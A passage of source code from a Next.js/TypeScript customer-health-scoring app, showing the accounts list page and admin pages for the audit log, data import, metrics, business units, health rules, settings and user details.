                  <td className="text-right tabular-nums text-xs">{arrM ? money(f.arrOf(k.id)) : "—"}</td>
                  <td className={`text-right tabular-nums text-xs ${d != null && d < 0 ? "text-rose-600" : ""}`}>{d ?? "—"}</td>
                  <td className="text-right"><Link className="link text-xs" href={`/w/accounts/${k.id}`}>Open →</Link></td>
                </tr>
              );
            })}
            {f.shown.length === 0 && <tr><td colSpan={7} className="text-sm text-slate-500">No child accounts match this slice.</td></tr>}
          </tbody>
        </table>
      </div>
    </section>
  );
}
```

### app/w/accounts/page.tsx

174 lines

```tsx
import Link from "next/link";
import { FilterBar } from "@/components/filter-bar";
import { BulkReassignBar, SelectAllAccounts } from "@/components/bulk-reassign";
import { requireTenant } from "@/lib/auth";
import { lookups, metricLites, parentFamilies, parentOptions, renewalDays, scopedAccounts, valuesByAccount, type AccountFilters, type AccountRow } from "@/lib/queries";
import { statusFromParam, statusLabel } from "@/lib/status";
import { tenantMetrics } from "@/lib/accounts";
import { assignableOwners, canManageAccounts } from "@/lib/scope";
import { formatMetricValue } from "@/lib/metric-utils";
import { arrMetric, familyStats, money } from "@/lib/hierarchy";
import { PageHeader, StatusBadge, Empty, Pill, fmtDate } from "@/components/ui";
import { AccountModal } from "@/components/account-modal";
import { ActionForm, Submit } from "@/components/forms";
import { recalcAllAction } from "@/app/actions/accounts";

const HIER_LABEL: Record<string, string> = { parent: "Parent accounts", child: "Child accounts", standalone: "Standalone accounts" };

export default async function AccountsPage({ searchParams }: { searchParams: Promise<AccountFilters> }) {
  const ctx = await requireTenant();
  const f = await searchParams;
  const rows = scopedAccounts(ctx, f);
  const metrics = tenantMetrics(ctx.tenant.id);
  const vals = valuesByAccount(ctx.tenant.id, rows.map((r) => r.id));
  const { users, bus, roles } = lookups(ctx.tenant.id);
  const families = parentFamilies(ctx);
  const manage = canManageAccounts(ctx);
  const rollup = f.rollup === "1";
  const qs = new URLSearchParams(Object.entries(f).filter(([k, v]) => v && k !== "rollup") as [string, string][]).toString();
  // URL params (e.g. from the Overview cards) pre-fill the filter bar
  const st = statusFromParam(f.status);
  const statusSel = st === "yellow" ? "amber" : st ?? "";
  const rd = renewalDays(f.renewal);
  const renewalOpts = [...new Set([30, 60, 90, ctx.tenant.renewal_window_days, ...(rd ? [rd] : [])])].sort((a, b) => a - b);
  const buIdx = bus.findIndex((b) => String(b.id) === f.bu);
  const buName = buIdx >= 0 ? bus[buIdx].name : null;
  // tree order: the next row is a child exactly when it sits deeper
  const hasSubUnits = buIdx >= 0 && (bus[buIdx + 1]?.depth ?? -1) > bus[buIdx].depth;
  const famName = families.find((x) => String(x.id) === f.family)?.name;

  // Tree view: keep the risk ordering, but list each visible Child right under its visible Parent.
  // Each physical account is still exactly one row (no double counting in the totals above).
  const byParent = new Map<number, AccountRow[]>();
  const ids = new Set(rows.map((r) => r.id));
  rows.forEach((r) => { if (r.parent_account_id != null && ids.has(r.parent_account_id)) byParent.set(r.parent_account_id, [...(byParent.get(r.parent_account_id) ?? []), r]); });
  const ordered: { r: AccountRow; nested: boolean }[] = [];
  rows.forEach((r) => {
    if (r.parent_account_id != null && ids.has(r.parent_account_id)) return; // emitted under its parent
    ordered.push({ r, nested: false });
    (byParent.get(r.id) ?? []).forEach((c) => ordered.push({ r: c, nested: true }));
  });

  // Family roll-up (Parent + its Children visible to this user)
  const arrM = arrMetric(ctx.tenant.id, metrics);
  const arrOf = (id: number) => (arrM ? vals.get(id)?.get(arrM.id)?.value_num ?? 0 : 0);
  const famRows = rollup ? new Map(rows.filter((r) => r.child_count > 0).map((p) => {
    const kids = scopedAccounts(ctx, { family: String(p.id) }).filter((k) => k.id !== p.id);
    const kv = arrM ? valuesByAccount(ctx.tenant.id, kids.map((k) => k.id)) : null;
    const famArr = (id: number) => (id === p.id ? arrOf(id) : arrM ? kv!.get(id)?.get(arrM.id)?.value_num ?? 0 : 0);
    return [p.id, familyStats(ctx.tenant, p, kids, famArr)] as const;
  })) : null;
  const withRollup = (on: boolean) => `/w/accounts?${new URLSearchParams({ ...Object.fromEntries(new URLSearchParams(qs)), ...(on ? { rollup: "1" } : {}) }).toString()}`;

  return (
    <div>
      <PageHeader
        title="Accounts"
        subtitle={`${rows.length} account(s) in your view${statusSel ? ` · ${statusSel === "unscored" ? "Not scored" : statusLabel(st)}` : ""}${rd ? ` · renewing in the next ${rd} days` : ""}${buName ? ` · ${buName}${hasSubUnits ? " incl. sub-units" : ""}` : ""}${f.hier && HIER_LABEL[f.hier] ? ` · ${HIER_LABEL[f.hier]}` : ""}${famName ? ` · ${famName} family` : ""}`}
        actions={
          <>
            <a className="btn-secondary" href={`/api/accounts/export?${qs}`}>Export .xlsx</a>
            {ctx.isAdmin && (
              <ActionForm action={recalcAllAction}><Submit className="btn-secondary" pendingText="Recalculating…">Recalculate All Scores</Submit></ActionForm>
            )}
            {manage && (
              <AccountModal buttonLabel="+ New account" owners={assignableOwners(ctx)} bus={bus} parents={parentOptions(ctx)} metrics={metricLites(ctx, metrics)} values={{}} canManage />
            )}
          </>
        }
      />
      <FilterBar active={!!qs} clearHref={rollup ? "/w/accounts?rollup=1" : "/w/accounts"}>
        <input name="q" defaultValue={f.q ?? ""} placeholder="Search account" className="input w-56" aria-label="Search account" />
        <select name="status" defaultValue={statusSel} className="input w-36" aria-label="Health status">
          <option value="">All statuses</option><option value="red">Red</option><option value="amber">Amber</option><option value="green">Green</option><option value="unscored">Not scored</option>
        </select>
        <select name="owner" defaultValue={f.owner ?? ""} className="input w-48" aria-label="Owner">
          <option value="">All owners</option><option value="none">Unassigned</option>
          {users.filter((u) => u.status === "active").map((u) => <option key={u.id} value={u.id}>{u.name}</option>)}
        </select>
        <select name="hier" defaultValue={f.hier ?? ""} className="input w-44" aria-label="Account hierarchy type">
          <option value="">All hierarchy types</option><option value="parent">Parent accounts</option><option value="child">Child accounts</option><option value="standalone">Standalone</option>
        </select>
        {families.length > 0 && (
          <select name="family" defaultValue={f.family ?? ""} className="input w-52" aria-label="Parent family">
            <option value="">All parent families</option>
            {families.map((p) => <option key={p.id} value={p.id}>{p.name} ({p.n + 1})</option>)}
          </select>
        )}
        <select name="bu" defaultValue={f.bu ?? ""} className="input w-48" aria-label="Internal business unit">
          <option value="">All internal units</option><option value="none">No unit</option>
          {bus.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}
        </select>
        <select name="renewal" defaultValue={rd ? `${rd}d` : ""} className="input w-44" aria-label="Renewal window">
          <option value="">Any renewal date</option>
          {renewalOpts.map((d) => <option key={d} value={`${d}d`}>Renewing ≤ {d} days</option>)}
        </select>
        <select name="role" defaultValue={f.role ?? ""} className="input w-44" aria-label="Owner role">
          <option value="">Any owner role</option>
          {roles.map((r) => <option key={r.id} value={r.id}>{r.name}</option>)}
        </select>
        {rollup && <input type="hidden" name="rollup" value="1" />}
      </FilterBar>
      {families.length > 0 && (
        <div className="mb-3 flex items-center gap-2 text-sm">
          <Link href={withRollup(!rollup)} className={rollup ? "btn-primary" : "btn-secondary"} aria-pressed={rollup}>{rollup ? "✓ " : ""}Show Family Roll-Up</Link>
          <span className="text-xs text-slate-500">Adds combined family {arrM?.name ?? "value"} and health counts to each Parent row. Totals above still count every account once.</span>
        </div>
      )}
      {rows.length === 0 ? (
        <Empty>No accounts match.</Empty>
      ) : (
        <>
        {manage && <BulkReassignBar owners={assignableOwners(ctx).map((o) => ({ id: o.id, name: o.name }))} />}
        <div className="card overflow-x-auto p-0">
          <table className="table">
            <thead>
              <tr>
                {manage && <th className="w-8"><SelectAllAccounts /></th>}
                <th>Account</th><th>Health</th><th>Owner</th><th>Internal unit</th><th>Renewal</th>
                {rollup && <th className="whitespace-nowrap">Family roll-up</th>}
                {metrics.map((m) => <th key={m.id} className="whitespace-nowrap">{m.name}</th>)}
              </tr>
            </thead>
            <tbody>
              {ordered.map(({ r, nested }) => {
                const fam = famRows?.get(r.id);
                return (
                  <tr key={r.id} className={`hover:bg-slate-50 ${nested ? "bg-slate-50/40" : ""}`}>
                    {manage && <td><input type="checkbox" name="ids" value={r.id} form="bulk-reassign" aria-label={`Select ${r.name}`} /></td>}
                    <td className="whitespace-nowrap" style={nested ? { paddingLeft: 32 } : undefined}>
                      {nested && <span className="mr-1 text-slate-300" aria-hidden="true">↳</span>}
                      <Link className="link font-medium" href={`/w/accounts/${r.id}`}>{r.name}</Link>
                      <div className="mt-0.5 flex flex-wrap gap-1">
                        {r.child_count > 0 && <Pill tone="indigo">Parent · {r.child_count} {r.child_count === 1 ? "child" : "children"}</Pill>}
                        {r.parent_account_id != null && <Pill>↳ Child of {r.parent_name ?? `#${r.parent_account_id}`}</Pill>}
                        {r.child_segment_label && <Pill tone="emerald">{r.child_segment_label}</Pill>}
                        {r.parent_account_id != null && r.parent_owner_id != null && r.owner_id !== r.parent_owner_id && <Pill tone="amber">Exception CSM</Pill>}
                      </div>
                    </td>
                    <td><StatusBadge status={r.status} score={r.score} /></td>
                    <td className="whitespace-nowrap text-xs">{r.owner_name ?? "—"}</td>
                    <td className="text-xs">{r.bu_name ?? "—"}</td>
                    <td className="whitespace-nowrap text-xs">{fmtDate(r.renewal_date)}</td>
                    {rollup && (
                      <td className="whitespace-nowrap text-xs">
                        {fam ? (
                          <>
                            {arrM && <div className="font-semibold tabular-nums">{money(fam.arrTotal)} <span className="font-normal text-slate-400">family {arrM.name}</span></div>}
                            <div className="tabular-nums"><span className="text-emerald-600">{fam.counts.green} G</span> · <span className="text-amber-600">{fam.counts.yellow} A</span> · <span className="text-rose-600">{fam.counts.red} R</span>{fam.counts.none ? <span className="text-slate-400"> · {fam.counts.none} n/s</span> : null}</div>
                          </>
                        ) : <span className="text-slate-300">—</span>}
                      </td>
                    )}
                    {metrics.map((m) => <td key={m.id} className="whitespace-nowrap text-xs">{formatMetricValue(m, vals.get(r.id)?.get(m.id))}</td>)}
                  </tr>
                );
              })}
            </tbody>
          </table>
        </div>
        </>
      )}
    </div>
  );
}
```

### app/w/admin/audit/page.tsx

24 lines

```tsx
import { requireTenantAdmin } from "@/lib/auth";
import { db } from "@/lib/db";
import { PageHeader } from "@/components/ui";
import { FilterBar } from "@/components/filter-bar";
import { AuditTable, type AuditRow } from "@/components/audit-table";

export default async function CompanyAudit({ searchParams }: { searchParams: Promise<{ q?: string }> }) {
  const ctx = await requireTenantAdmin();
  const { q } = await searchParams;
  const params: (string | number)[] = [ctx.tenant.id];
  let extra = "";
  if (q) { extra = " AND (l.action LIKE ? OR l.details LIKE ? OR l.actor_email LIKE ?)"; params.push(`%${q}%`, `%${q}%`, `%${q}%`); }
  const rows = db().prepare(
    `SELECT l.*, a.name account_name FROM audit_log l LEFT JOIN accounts a ON a.id = l.account_id
     WHERE l.scope = 'company' AND l.tenant_id = ?${extra} ORDER BY l.id DESC LIMIT 500`
  ).all(...params) as AuditRow[];
  return (
    <div className="max-w-6xl">
      <PageHeader title="Company Audit Log" subtitle="User, configuration, account and metric changes in this workspace (latest 500)." />
      <FilterBar active={!!q} clearHref="/w/admin/audit"><input name="q" defaultValue={q ?? ""} placeholder="Search action, details or user" className="input w-80" aria-label="Search action, details or user" /></FilterBar>
      <AuditTable rows={rows} />
    </div>
  );
}
```

### app/w/admin/import/page.tsx

21 lines

```tsx
import { requireTenantAdmin } from "@/lib/auth";
import { tenantMetrics } from "@/lib/accounts";
import { lookups } from "@/lib/queries";
import { PageHeader } from "@/components/ui";
import { Importer } from "@/components/importer";

export default async function ImportPage() {
  const ctx = await requireTenantAdmin();
  const { users, bus } = lookups(ctx.tenant.id);
  const metrics = tenantMetrics(ctx.tenant.id).map((m) => ({ id: m.id, name: m.name, format: m.format }));
  return (
    <div className="max-w-6xl">
      <PageHeader
        title="Import Excel / CSV"
        subtitle="Upload .xlsx or .csv, map columns to account fields and metrics, then import. Files are parsed in your browser; nothing leaves this machine."
        actions={<a className="btn-secondary" href="/api/template">Download .xlsx Template</a>}
      />
      <Importer metrics={metrics} users={users.filter((u) => u.status === "active")} bus={bus} />
    </div>
  );
}
```

### app/w/admin/metrics/page.tsx

38 lines

```tsx
import { requireTenantAdmin } from "@/lib/auth";
import { db } from "@/lib/db";
import { tenantMetrics } from "@/lib/accounts";
import { metricOptions, nodeMetricIds } from "@/lib/metric-utils";
import { PageHeader } from "@/components/ui";
import { ActionForm, Submit } from "@/components/forms";
import { MetricFields } from "@/components/metric-form";
import { MetricRow } from "@/components/metric-row";
import { createMetricAction } from "@/app/actions/config";
import type { Rule } from "@/lib/types";

export default async function MetricsPage() {
  const ctx = await requireTenantAdmin();
  const metrics = tenantMetrics(ctx.tenant.id);
  const counts = new Map((db().prepare("SELECT metric_id, COUNT(*) c FROM metric_values WHERE tenant_id = ? GROUP BY metric_id").all(ctx.tenant.id) as { metric_id: number; c: number }[]).map((r) => [r.metric_id, r.c]));
  const rules = db().prepare("SELECT condition_json FROM rules WHERE tenant_id = ?").all(ctx.tenant.id) as Pick<Rule, "condition_json">[];
  const usage = new Map<number, number>();
  rules.forEach((r) => { try { nodeMetricIds(JSON.parse(r.condition_json)).forEach((id) => usage.set(id, (usage.get(id) ?? 0) + 1)); } catch {} });
  return (
    <div className="max-w-6xl space-y-6">
      <PageHeader title="Metric Registry" subtitle="The signals your organisation tracks. These drive import mapping, the rule builder, account views and the Excel template." />
      <div className="card">
        <h2 className="h2 mb-3">Add metric</h2>
        <ActionForm action={createMetricAction} resetOnSuccess>
          <MetricFields />
          <div className="mt-3"><Submit>Add metric</Submit></div>
        </ActionForm>
      </div>
      <div className="card">
        <h2 className="h2 mb-1">Metrics ({metrics.length})</h2>
        {metrics.length === 0 ? <p className="muted">No metrics defined.</p> : metrics.map((m) => (
          <MetricRow key={m.id} used={usage.get(m.id) ?? 0}
            m={{ id: m.id, name: m.name, kind: m.kind, format: m.format, direction: m.direction, editable_by: m.editable_by, options: metricOptions(m), description: m.description, values: counts.get(m.id) ?? 0, category: m.category }} />
        ))}
      </div>
    </div>
  );
}
```

### app/w/admin/org/page.tsx

133 lines

```tsx
import { requireTenantAdmin } from "@/lib/auth";
import { db } from "@/lib/db";
import { buTree } from "@/lib/bu";
import { countryCode } from "@/lib/countries";
import { PageHeader, Pill } from "@/components/ui";
import { ActionForm, Submit, ConfirmSubmit } from "@/components/forms";
import { CountrySelect } from "@/components/country-select";
import { createBuAction, createLookupAction, deleteLookupAction, renameLookupAction, updateBuAction } from "@/app/actions/org";

const SECTOR_SUGGESTIONS = [
  "Automobile", "Banking & Financial Services", "Consumer Goods", "Education", "Energy & Utilities", "Government",
  "Healthcare", "Insurance", "IT Sector", "Logistics", "Manufacturing", "Media & Telecom", "Pharma", "Retail", "SaaS / Software",
];

function RolesSection({ rows }: { rows: { id: number; name: string; n: number }[] }) {
  return (
    <div className="card">
      <h2 className="h2">Roles</h2>
      <p className="muted mb-3">e.g. CEO, COO, VP Customer Success, Director, Manager, Enterprise CSM, CS Specialist</p>
      <ActionForm action={createLookupAction.bind(null, "roles")} resetOnSuccess className="mb-4 flex gap-2">
        <input name="name" placeholder="Name (or several, comma separated)" className="input" required />
        <Submit>Add</Submit>
      </ActionForm>
      <table className="table">
        <thead><tr><th>Name</th><th>Users</th><th /></tr></thead>
        <tbody>
          {rows.map((r) => (
            <tr key={r.id}>
              <td>
                <ActionForm action={renameLookupAction.bind(null, "roles", r.id)} className="flex gap-2">
                  <input name="name" defaultValue={r.name} className="input" required aria-label="Role name" />
                  <Submit className="btn-ghost">Rename</Submit>
                </ActionForm>
              </td>
              <td className="text-xs">{r.n}</td>
              <td className="text-right"><form action={deleteLookupAction.bind(null, "roles", r.id)}><ConfirmSubmit className="btn-ghost text-rose-600">Delete</ConfirmSubmit></form></td>
            </tr>
          ))}
          {rows.length === 0 && <tr><td colSpan={3} className="text-slate-500">None yet.</td></tr>}
        </tbody>
      </table>
    </div>
  );
}

export default async function OrgPage() {
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant.id;
  const roles = db().prepare("SELECT r.id, r.name, (SELECT COUNT(*) FROM users u WHERE u.role_id = r.id) n FROM roles r WHERE r.tenant_id = ? ORDER BY r.name").all(t) as { id: number; name: string; n: number }[];
  const tree = buTree(t);
  const usersBy = new Map((db().prepare("SELECT bu_id, COUNT(*) n FROM users WHERE tenant_id = ? AND bu_id IS NOT NULL GROUP BY bu_id").all(t) as { bu_id: number; n: number }[]).map((r) => [r.bu_id, r.n]));
  const accBy = new Map((db().prepare("SELECT bu_id, COUNT(*) n FROM accounts WHERE tenant_id = ? AND bu_id IS NOT NULL GROUP BY bu_id").all(t) as { bu_id: number; n: number }[]).map((r) => [r.bu_id, r.n]));
  const rollup = (id: number, m: Map<number, number>) => tree.filter((d) => d.id === id || d.path.includes(id)).reduce((s, d) => s + (m.get(d.id) ?? 0), 0);

  return (
    <div className="max-w-6xl space-y-6">
      <PageHeader title="Roles & Business Units" subtitle="Define your own company's titles and internal teams. They populate every dropdown: users, account assignment, import mapping and filters." />
      <datalist id="sector-suggestions">{SECTOR_SUGGESTIONS.map((s) => <option key={s} value={s} />)}</datalist>

      <div className="card">
        <h2 className="h2">Internal Business Units / Teams</h2>
        <p className="muted mb-3">
          Model <strong>your own</strong> organisation: top-level units (e.g. Global CS) with regional or industry sub-units under them (e.g. EMEA CS Team, Healthcare Pod).
          Filtering on or granting access to a parent unit includes every sub-unit beneath it.
        </p>
        <p className="mb-3 rounded-md border border-indigo-100 bg-indigo-50/60 px-3 py-2 text-xs text-slate-600">
          Looking to group a <strong>customer&apos;s</strong> parent company and its subsidiaries (e.g. Bluefin Logistics HQ → Germany, India, China)?
          That is a <strong>Parent / Child account hierarchy</strong>, set on each account under <a className="link" href="/w/accounts">Accounts</a> (Edit account → Customer account hierarchy).
        </p>
        <ActionForm action={createBuAction} resetOnSuccess className="mb-5 grid gap-3 rounded-md border border-slate-200 bg-slate-50 p-3 md:grid-cols-5">
          <div className="md:col-span-2"><label className="label" htmlFor="bu-new-name">Unit name</label><input id="bu-new-name" name="name" placeholder="e.g. EMEA CS Team (comma separate for several)" className="input" required /></div>
          <div><label className="label" htmlFor="bu-new-parent">Parent unit</label>
            <select id="bu-new-parent" name="parent_bu_id" className="input"><option value="">— Top level</option>{tree.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}</select></div>
          <div><label className="label" htmlFor="bu-new-country">Country</label><CountrySelect id="bu-new-country" emptyLabel="— Any" /></div>
          <div><label className="label" htmlFor="bu-new-sector">Industry / sector</label><input id="bu-new-sector" name="industry_sector" list="sector-suggestions" maxLength={60} placeholder="e.g. Pharma" className="input" /></div>
          <div className="md:col-span-5"><Submit>Add unit</Submit></div>
        </ActionForm>

        {tree.length === 0 ? <p className="muted">None yet.</p> : (
          <table className="table">
            <thead><tr><th>Unit</th><th>Tags</th><th className="text-right">Users</th><th className="text-right">Accounts</th><th /></tr></thead>
            <tbody>
              {tree.map((b) => {
                const below = new Set(tree.filter((d) => d.id === b.id || d.path.includes(b.id)).map((d) => d.id));
                const accTotal = rollup(b.id, accBy);
                const usersTotal = rollup(b.id, usersBy);
                return (
                  <tr key={b.id}>
                    <td style={{ paddingLeft: 12 + b.depth * 24 }}>
                      <span className="mr-1.5 text-slate-300">{b.depth ? "└" : "■"}</span>
                      <span className="font-medium">{b.name}</span>
                      <details className="mt-1">
                        <summary className="cursor-pointer text-xs text-indigo-600">Edit</summary>
                        <ActionForm action={updateBuAction.bind(null, b.id)} className="mt-2 grid w-[34rem] max-w-full gap-2 md:grid-cols-2">
                          <div><label className="label">Name</label><input name="name" defaultValue={b.name} className="input" required /></div>
                          <div><label className="label">Parent unit</label>
                            <select name="parent_bu_id" defaultValue={b.parent_bu_id ?? ""} className="input">
                              <option value="">— Top level</option>
                              {/* a unit cannot move under itself or its own sub-units */}
                              {tree.filter((o) => !below.has(o.id)).map((o) => <option key={o.id} value={o.id}>{o.label}</option>)}
                            </select></div>
                          <div><label className="label">Country</label><CountrySelect defaultValue={b.country} emptyLabel="— Any" /></div>
                          <div><label className="label">Industry / sector</label><input name="industry_sector" defaultValue={b.industry_sector ?? ""} list="sector-suggestions" maxLength={60} className="input" /></div>
                          <div className="md:col-span-2"><Submit className="btn-secondary">Save unit</Submit></div>
                        </ActionForm>
                      </details>
                    </td>
                    <td>
                      <div className="flex flex-wrap gap-1">
                        {b.country && <span title={b.country}><Pill tone="indigo">{countryCode(b.country) ?? ""} · {b.country}</Pill></span>}
                        {!b.country && b.effective_country && <span title="Inherited from parent unit"><Pill>{b.effective_country} (inherited)</Pill></span>}
                        {b.industry_sector && <Pill tone="emerald">{b.industry_sector}</Pill>}
                        {!b.effective_country && !b.industry_sector && <span className="text-xs text-slate-400">—</span>}
                      </div>
                    </td>
                    <td className="text-right text-xs">{usersBy.get(b.id) ?? 0}{usersTotal !== (usersBy.get(b.id) ?? 0) && <div className="text-slate-400">{usersTotal} incl. sub-units</div>}</td>
                    <td className="text-right text-xs">{accBy.get(b.id) ?? 0}{accTotal !== (accBy.get(b.id) ?? 0) && <div className="text-slate-400">{accTotal} incl. sub-units</div>}</td>
                    <td className="text-right"><form action={deleteLookupAction.bind(null, "business_units", b.id)}><ConfirmSubmit className="btn-ghost text-rose-600">Delete</ConfirmSubmit></form></td>
                  </tr>
                );
              })}
            </tbody>
          </table>
        )}
      </div>

      <div className="grid gap-6 lg:grid-cols-2">
        <RolesSection rows={roles} />
      </div>
      <p className="muted">Deleting a role or unit clears it from users and accounts; it does not delete them. A deleted unit&apos;s sub-units move up to its parent. Reporting lines are set per user under Users &amp; Access and support unlimited depth.</p>
    </div>
  );
}
```

### app/w/admin/rules/page.tsx

51 lines

```tsx
import { requireTenantAdmin } from "@/lib/auth";
import { db } from "@/lib/db";
import { tenantMetrics } from "@/lib/accounts";
import { describeNode, metricOptions } from "@/lib/metric-utils";
import { PageHeader } from "@/components/ui";
import { ActionForm, Submit } from "@/components/forms";
import { RuleEditor } from "@/components/rule-builder";
import { RuleRow } from "@/components/rule-row";
import { recalcAllAction } from "@/app/actions/accounts";
import type { ConditionNode, Explain, Rule } from "@/lib/types";

export default async function RulesPage() {
  const ctx = await requireTenantAdmin();
  const metrics = tenantMetrics(ctx.tenant.id);
  const mm = new Map(metrics.map((m) => [m.id, m]));
  const rb = metrics.map((m) => ({ id: m.id, name: m.name, format: m.format, options: metricOptions(m) }));
  const rules = db().prepare("SELECT * FROM rules WHERE tenant_id = ? ORDER BY sort_order, id").all(ctx.tenant.id) as Rule[];
  const hits = new Map<number, number>();
  (db().prepare("SELECT explain_json FROM accounts WHERE tenant_id = ? AND explain_json IS NOT NULL").all(ctx.tenant.id) as { explain_json: string }[])
    .forEach((a) => {
      const ex = JSON.parse(a.explain_json) as Explain;
      [...ex.fired, ...(ex.trend ?? [])].forEach((f) => hits.set(f.ruleId, (hits.get(f.ruleId) ?? 0) + 1));
    });
  const t = ctx.tenant;
  return (
    <div className="max-w-6xl space-y-6">
      <PageHeader
        title="Health Rules"
        subtitle={`Every account starts at ${t.base_score}. Fired rules add/deduct points. Green ≥ ${t.green_min}, Amber ≥ ${t.yellow_min}, else Red. A rule flag can force Amber/Red regardless of score. Missing data never fires a condition.`}
        actions={<ActionForm action={recalcAllAction}><Submit className="btn-secondary" pendingText="Recalculating…">Recalculate All Scores</Submit></ActionForm>}
      />
      <div className="card">
        <h2 className="h2 mb-3">New rule</h2>
        <RuleEditor metrics={rb} />
      </div>
      <div className="card">
        <h2 className="h2 mb-1">Rules ({rules.length})</h2>
        {rules.length === 0 && <p className="muted">No rules yet.</p>}
        {rules.map((r) => {
          let cond: ConditionNode;
          try { cond = JSON.parse(r.condition_json); } catch { cond = { type: "group", op: "AND", children: [] }; }
          return (
            <RuleRow key={r.id} metrics={rb} hits={hits.get(r.id) ?? 0} text={describeNode(cond, mm)}
              rule={{ id: r.id, name: r.name, points: r.points, flag: r.flag, active: !!r.active, condition: cond, recommendation: r.recommendation ?? "", raise_alert: !!r.raise_alert,
                kind: r.kind ?? "metric", drop_points: r.drop_points, lookback_days: r.lookback_days }} />
          );
        })}
      </div>
    </div>
  );
}
```

### app/w/admin/settings/page.tsx

35 lines

```tsx
import { requireTenantAdmin } from "@/lib/auth";
import { PageHeader } from "@/components/ui";
import { ActionForm, Submit } from "@/components/forms";
import { updateCompanySettingsAction } from "@/app/actions/config";

export default async function SettingsPage() {
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant;
  return (
    <div className="max-w-3xl space-y-6">
      <PageHeader title="Scoring & Schedule" subtitle={`${t.name} · ${t.plan_tier} plan · ${t.seat_limit} seats (managed by the platform owner)`} />
      <ActionForm action={updateCompanySettingsAction} className="space-y-6">
        <div className="card">
          <h2 className="h2 mb-3">Digest &amp; Action Report schedule</h2>
          <p className="muted mb-3">Sets the comparison window for score drops in the in-app report (Phase 1: no email/Slack delivery).</p>
          <div className="grid gap-3 md:grid-cols-3">
            <div><label className="label">Reporting cadence</label>
              <select name="report_schedule" defaultValue={t.report_schedule} className="input"><option value="daily">Daily</option><option value="weekly">Weekly</option><option value="monthly">Monthly</option></select></div>
            <div><label className="label">Upcoming renewal window (days)</label><input name="renewal_window_days" type="number" defaultValue={t.renewal_window_days} className="input" required /></div>
            <div><label className="label">Manual field is stale after (days)</label><input name="stale_days" type="number" defaultValue={t.stale_days} className="input" required /></div>
          </div>
        </div>
        <div className="card">
          <h2 className="h2 mb-3">Score bands</h2>
          <div className="grid gap-3 md:grid-cols-3">
            <div><label className="label">Starting base score</label><input name="base_score" type="number" defaultValue={t.base_score} className="input" required /></div>
            <div><label className="label">Green at or above</label><input name="green_min" type="number" defaultValue={t.green_min} className="input" required /></div>
            <div><label className="label">Amber at or above (else Red)</label><input name="yellow_min" type="number" defaultValue={t.yellow_min} className="input" required /></div>
          </div>
        </div>
        <Submit>Save &amp; recalculate</Submit>
      </ActionForm>
    </div>
  );
}
```

### app/w/admin/users/[id]/page.tsx

135 lines

```tsx
import Link from "next/link";
import { notFound } from "next/navigation";
import { requireTenantAdmin } from "@/lib/auth";
import { db } from "@/lib/db";
import { lookups } from "@/lib/queries";
import { subtreeUserIds } from "@/lib/scope";
import { PageHeader, Pill } from "@/components/ui";
import { ActionForm, Submit } from "@/components/forms";
import { deleteUserAction, offboardUserAction, resetUserPasswordAction, unlockUserAction, setUserGrantsAction, setUserStatusAction, updateUserAction } from "@/app/actions/org";
import type { User } from "@/lib/types";
import { CountrySelect } from "@/components/country-select";
import { USER_DELETE_REASONS } from "@/lib/constants";
import { lockedUntil, lockTime } from "@/lib/login-guard";

export default async function UserDetail({ params }: { params: Promise<{ id: string }> }) {
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant.id;
  const id = Number((await params).id);
  const u = db().prepare("SELECT * FROM users WHERE id = ? AND tenant_id = ?").get(id, t) as User | undefined;
  if (!u) notFound();
  const { users, roles, bus } = lookups(t);
  const below = new Set(subtreeUserIds(t, id));
  const managerOptions = users.filter((x) => x.status === "active" && !below.has(x.id));
  const accounts = db().prepare("SELECT id, name FROM accounts WHERE tenant_id = ? ORDER BY name").all(t) as { id: number; name: string }[];
  const buGrants = new Set((db().prepare("SELECT bu_id FROM user_bu_grants WHERE user_id = ?").all(id) as { bu_id: number }[]).map((r) => r.bu_id));
  const accGrants = new Set((db().prepare("SELECT account_id FROM user_account_grants WHERE user_id = ?").all(id) as { account_id: number }[]).map((r) => r.account_id));
  const owned = (db().prepare("SELECT COUNT(*) c FROM accounts WHERE owner_id = ?").get(id) as { c: number }).c;
  const directs = db().prepare("SELECT name FROM users WHERE reports_to = ? ORDER BY name").all(id) as { name: string }[];
  const manager = u.reports_to ? users.find((x) => x.id === u.reports_to) : undefined;
  const subtreeAccounts = (db().prepare(`SELECT COUNT(*) c FROM accounts WHERE tenant_id = ? AND owner_id IN (${[...below].map(() => "?").join(",")})`).get(t, ...below) as { c: number }).c;

  return (
    <div className="max-w-5xl space-y-6">
      <div className="text-sm"><Link href="/w/admin/users" className="link">← Users &amp; Access</Link></div>
      <PageHeader
        title={u.name}
        subtitle={`${u.email} · owns ${owned} account(s) · ${directs.length} direct report(s) · sees ${subtreeAccounts} account(s) via hierarchy`}
        actions={
          <>
            <ActionForm action={setUserStatusAction.bind(null, id, u.status === "active" ? "disabled" : "active")}>
              <Submit className="btn-secondary">{u.status === "active" ? "Disable (no transfer)" : "Enable"}</Submit>
            </ActionForm>
            {lockedUntil(u.email) && <ActionForm action={unlockUserAction.bind(null, id)}><Submit className="btn-primary">Unlock sign-in</Submit></ActionForm>}
            <ActionForm action={resetUserPasswordAction.bind(null, id)}><Submit className="btn-secondary">Reset password</Submit></ActionForm>
          </>
        }
      />
      <div className="flex gap-2">
        {u.status === "active" ? <Pill tone="emerald">Active</Pill> : <Pill tone="rose">Disabled</Pill>}
        {u.is_company_admin ? <Pill tone="indigo">Company Admin</Pill> : null}
        {lockedUntil(u.email) && <Pill tone="amber">Sign-in locked until {lockTime(lockedUntil(u.email)!)} after too many wrong passwords</Pill>}
      </div>

      <div className="card">
        <h2 className="h2 mb-3">Profile &amp; reporting line</h2>
        <ActionForm action={updateUserAction.bind(null, id)} className="grid gap-3 md:grid-cols-3">
          <div><label className="label">Name</label><input name="name" defaultValue={u.name} className="input" required /></div>
          <div><label className="label">Email</label><input name="email" type="email" defaultValue={u.email} className="input" required /></div>
          <div><label className="label">Role</label><select name="role_id" defaultValue={u.role_id ?? ""} className="input"><option value="">—</option>{roles.map((r) => <option key={r.id} value={r.id}>{r.name}</option>)}</select></div>
          <div><label className="label">Primary Business Unit</label><select name="bu_id" defaultValue={u.bu_id ?? ""} className="input"><option value="">—</option>{bus.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}</select></div>
          <div><label className="label">Designation</label><input name="designation" defaultValue={u.designation ?? ""} maxLength={100} className="input" /></div>
